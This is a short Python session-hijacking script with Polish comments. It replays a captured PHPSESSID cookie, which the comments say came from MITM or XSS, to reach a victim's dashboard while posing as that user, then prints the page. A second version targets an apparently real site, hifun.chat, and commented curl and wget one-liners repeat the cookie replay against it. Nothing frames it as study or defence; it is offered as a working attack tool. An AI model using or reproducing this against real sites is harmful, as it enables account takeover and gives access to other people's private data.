import requests

# Adres serwera, na którym jest sesja
url = "http://example.com/user/dashboard"

# Przechwycone ciasteczko sesyjne (np. z ataku MITM lub XSS)
session_cookie = "PHPSESSID=abcd1234efgh5678"

# Dodaj ciasteczko do nagłówków
cookies = {}
for pair in session_cookie.split(";"):
    if "=" in pair:
        key, val = pair.strip().split("=", 1)
        cookies[key] = val

print(f"[*] Używam przechwyconego ciasteczka sesji: {cookies}")

# Wysyłamy zapytanie z ciasteczkiem sesji (udając użytkownika)
response = requests.get(url, cookies=cookies)

if response.status_code == 200:
    print("[+] Udało się uzyskać dostęp jako ofiara!")
    print("Treść strony:")
    print(response.text[:500])  # wypisz pierwsze 500 znaków strony
else:
    print("[-] Nie udało się uzyskać dostępu. Kod:", response.status_code)

import requests

def main():
    url = "http://hifun.chat/"
    session_cookie = "PHPSESSID=abcd1234efgh5678"

    cookies = {}
    for pair in session_cookie.split(";"):
        if "=" in pair:
            key, val = pair.strip().split("=", 1)
            cookies[key] = val

    print(f"[*] Używam przechwyconego ciasteczka sesji: {cookies}")

    response = requests.get(url, cookies=cookies)

    if response.status_code == 200:
        print("[+] Udało się uzyskać dostęp jako ofiara!")
        print("Treść strony:")
        print(response.text[:500])
    else:
        print("[-] Nie udało się uzyskać dostępu. Kod:", response.status_code)

if __name__ == "__main__":
    main()

#curl -b "PHPSESSID=abcd1234efgh5678" http://hifun.chat/
#wget --header="Cookie: PHPSESSID=abcd1234efgh5678" http://hifun.chat/
